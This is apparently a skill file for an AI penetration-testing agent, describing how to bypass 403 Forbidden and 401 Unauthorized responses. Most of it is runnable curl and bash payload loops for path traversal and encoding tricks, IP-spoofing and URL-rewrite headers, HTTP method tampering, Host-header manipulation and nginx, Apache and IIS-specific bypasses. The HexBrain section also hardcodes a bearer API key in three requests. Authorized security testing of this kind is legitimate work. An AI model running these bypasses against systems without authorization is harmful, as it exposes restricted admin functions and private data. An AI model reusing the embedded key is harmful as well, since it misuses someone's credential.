---
name: forbidden-bypass
description: "Bypass 403 Forbidden and 401 Unauthorized responses using path manipulation, header injection, HTTP method tampering, URL encoding tricks, and protocol downgrade techniques to access restricted resources."
---

## When to use

- An endpoint returns 403 Forbidden or 401 Unauthorized.
- Access control appears to be enforced at a reverse proxy, WAF, or middleware layer rather than at the application level.
- Admin panels, internal APIs, or restricted paths are discovered during recon.
- Path-based access control rules may have bypass-able patterns.
- Testing whether authorization is enforced consistently across different request variations.

## Inputs

| Input | Detail |
|---|---|
| Restricted URL(s) | Endpoints returning 403/401 |
| Baseline response | Full 403/401 response body and headers for comparison |
| Technology stack | Reverse proxy (nginx, Apache, HAProxy), WAF, framework |
| Valid session tokens | Account A and Account B bearer tokens |
| Recording proxy | All requests through ARTEX recording proxy |

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/restricted-path"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-sS` — silent with errors shown
- `-w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n"` — log status and size
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, gather bypass techniques from HexBrain:

```bash
# 1. Search for 403 bypass reports
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/reports/search?query=403+bypass+forbidden+access+control+path+traversal&limit=15"

# 2. Get access control bypass payloads
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/payloads?topic=Access%20Control&limit=20"

# 3. Get WAF/proxy bypass techniques
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/bypasses?protection=waf&limit=15"
```

HexBrain calls go DIRECTLY (no proxy) — they are intelligence lookups, not attack traffic.

## Procedure

### Phase 1 — Path Manipulation

1. **Test path traversal variations.** For a 403 on `/admin`:

   ```bash
   TARGET="https://TARGET_HOST"
   RESTRICTED="/admin"
   PROXY="--proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem"

   for path in \
     "${RESTRICTED}" \
     "${RESTRICTED}/" \
     "${RESTRICTED}/." \
     "${RESTRICTED}/.." \
     "${RESTRICTED}..;/" \
     "${RESTRICTED};/" \
     "/${RESTRICTED}//" \
     "/./${RESTRICTED}" \
     "/./${RESTRICTED}/./" \
     "/${RESTRICTED}/.randomstring" \
     "/${RESTRICTED}..;/anything" \
     "/${RESTRICTED}%20" \
     "/${RESTRICTED}%09" \
     "/${RESTRICTED}?" \
     "/${RESTRICTED}?anything" \
     "/${RESTRICTED}#" \
     "/${RESTRICTED}#anything" \
     ; do
     CODE=$(curl -sS $PROXY -o /dev/null -w "%{http_code}" "${TARGET}${path}")
     [ "$CODE" != "403" ] && echo "BYPASS: ${path} -> ${CODE}"
   done
   ```

2. **Test URL encoding bypass.**

   ```bash
   # Single encoding
   # /admin → /%61%64%6d%69%6e
   curl -sS $PROXY -o /dev/null -w "HTTP_STATUS:%{http_code}\n" \
     --path-as-is "${TARGET}/%61%64%6d%69%6e"

   # Double encoding
   # /admin → /%2561%2564%256d%2569%256e
   curl -sS $PROXY -o /dev/null -w "HTTP_STATUS:%{http_code}\n" \
     --path-as-is "${TARGET}/%2561%2564%256d%2569%256e"

   # Unicode/overlong UTF-8 encoding
   curl -sS $PROXY -o /dev/null -w "HTTP_STATUS:%{http_code}\n" \
     --path-as-is "${TARGET}/..%c0%af${RESTRICTED}"

   curl -sS $PROXY -o /dev/null -w "HTTP_STATUS:%{http_code}\n" \
     --path-as-is "${TARGET}/..%ef%bc%8f${RESTRICTED}"
   ```

3. **Test case variation** (case-insensitive filesystems/routing):
   ```bash
   for variant in "/Admin" "/ADMIN" "/aDmIn" "/admin" "/AdMiN"; do
     CODE=$(curl -sS $PROXY -o /dev/null -w "%{http_code}" "${TARGET}${variant}")
     [ "$CODE" != "403" ] && echo "CASE_BYPASS: ${variant} -> ${CODE}"
   done
   ```

### Phase 2 — Header-Based Bypass

4. **Test IP spoofing headers.** Some reverse proxies/WAFs trust these headers for access control:

   ```bash
   HEADERS=(
     "X-Forwarded-For: 127.0.0.1"
     "X-Original-URL: /admin"
     "X-Rewrite-URL: /admin"
     "X-Custom-IP-Authorization: 127.0.0.1"
     "X-Forwarded-Host: 127.0.0.1"
     "X-Host: 127.0.0.1"
     "X-Remote-IP: 127.0.0.1"
     "X-Remote-Addr: 127.0.0.1"
     "X-Client-IP: 127.0.0.1"
     "X-Real-IP: 127.0.0.1"
     "True-Client-IP: 127.0.0.1"
     "Cluster-Client-IP: 127.0.0.1"
     "Forwarded: for=127.0.0.1"
     "X-ProxyUser-IP: 127.0.0.1"
     "CF-Connecting-IP: 127.0.0.1"
   )

   for header in "${HEADERS[@]}"; do
     CODE=$(curl -sS $PROXY -o /dev/null -w "%{http_code}" \
       -H "$header" "${TARGET}${RESTRICTED}")
     [ "$CODE" != "403" ] && echo "HEADER_BYPASS: ${header} -> ${CODE}"
   done
   ```

5. **Test X-Original-URL / X-Rewrite-URL** (nginx/IIS specific):
   ```bash
   # Request root but override path via header
   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -H "X-Original-URL: /admin" "${TARGET}/"

   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -H "X-Rewrite-URL: /admin" "${TARGET}/"
   ```

6. **Test Referer-based access control:**
   ```bash
   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -H "Referer: ${TARGET}/admin" "${TARGET}${RESTRICTED}"

   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -H "Referer: https://localhost/admin" "${TARGET}${RESTRICTED}"
   ```

### Phase 3 — HTTP Method Tampering

7. **Test alternative HTTP methods:**

   ```bash
   for method in GET POST PUT PATCH DELETE HEAD OPTIONS TRACE CONNECT \
     PROPFIND MOVE COPY LOCK UNLOCK MKCOL; do
     CODE=$(curl -sS $PROXY -o /dev/null -w "%{http_code}" \
       -X "$method" "${TARGET}${RESTRICTED}")
     echo "METHOD: ${method} -> ${CODE}"
   done
   ```

8. **Test method override headers:**
   ```bash
   # Some frameworks support method override via headers
   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -X POST -H "X-HTTP-Method-Override: GET" "${TARGET}${RESTRICTED}"

   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -X POST -H "X-Method-Override: GET" "${TARGET}${RESTRICTED}"

   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     -X POST -H "X-HTTP-Method: GET" "${TARGET}${RESTRICTED}"
   ```

### Phase 4 — Protocol and Version Tricks

9. **Test HTTP version downgrade:**
   ```bash
   # HTTP/1.0 (may bypass HTTP/1.1-specific middleware)
   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     --http1.0 "${TARGET}${RESTRICTED}"

   # HTTP/2
   curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
     --http2 "${TARGET}${RESTRICTED}"
   ```

10. **Test Host header manipulation:**
    ```bash
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -H "Host: localhost" "${TARGET}${RESTRICTED}"

    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -H "Host: 127.0.0.1" "${TARGET}${RESTRICTED}"

    # Port appended
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -H "Host: TARGET_HOST:8080" "${TARGET}${RESTRICTED}"
    ```

### Phase 5 — Content-Type and Body Tricks

11. **Test with request body on GET:**
    ```bash
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -X GET -H "Content-Type: application/json" \
      -d '{}' "${TARGET}${RESTRICTED}"

    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -X GET -H "Content-Type: application/x-www-form-urlencoded" \
      -d 'x=1' "${TARGET}${RESTRICTED}"
    ```

12. **Test wildcard Content-Type:**
    ```bash
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      -H "Content-Type: */*" "${TARGET}${RESTRICTED}"
    ```

### Phase 6 — Technology-Specific Bypasses

13. **Nginx-specific:**
    ```bash
    # Nginx merge_slashes
    curl -sS $PROXY --path-as-is -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}//admin"

    # Nginx $uri vs $request_uri
    curl -sS $PROXY --path-as-is -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}/admin..;/"
    ```

14. **Apache-specific:**
    ```bash
    # Apache path normalization
    curl -sS $PROXY --path-as-is -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}/admin/.%00"

    # .htaccess bypass via filename tricks
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}/Admin%20"
    ```

15. **IIS-specific:**
    ```bash
    # IIS short filename
    curl -sS $PROXY -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}/ADMIN~1"

    # IIS unicode
    curl -sS $PROXY --path-as-is -w "\nHTTP_STATUS:%{http_code}\n" \
      "${TARGET}/%c0%afadmin"
    ```

## Severity Classification

| Finding | Severity | CVSS Estimate |
|---|---|---|
| 403 bypass exposes admin panel with sensitive actions | Critical | 9.1 |
| 403 bypass exposes user PII or financial data | High | 8.5 |
| 403 bypass reaches internal API endpoints | High | 7.5 |
| 403 bypass via header spoofing (requires specific header) | Medium | 6.5 |
| 403 bypass shows different content but no sensitive data | Low | 3.5 |
| Path normalization difference (no data exposure) | Informational | — |

## References

- OWASP Testing Guide — Testing for Bypassing Authorization Schema (WSTG-ATHZ-02)
- CWE-284: Improper Access Control
- CWE-863: Incorrect Authorization
- HackTricks — 403 & 401 Bypasses
- Orange Tsai — Breaking Parser Logic (path normalization research)
- PortSwigger — Access Control Vulnerabilities

## triage-validation hand-off

After completing 403 bypass testing, hand all findings to the [triage-validation](../triage-validation/SKILL.md) skill. Each finding must include:
- Candidate ID: `FORBID-{sequential}`
- Original 403 request and response
- Bypass request (exact curl command) and response showing access
- Data or functionality exposed by the bypass
- Technology-specific bypass technique used
- Severity from the classification table above
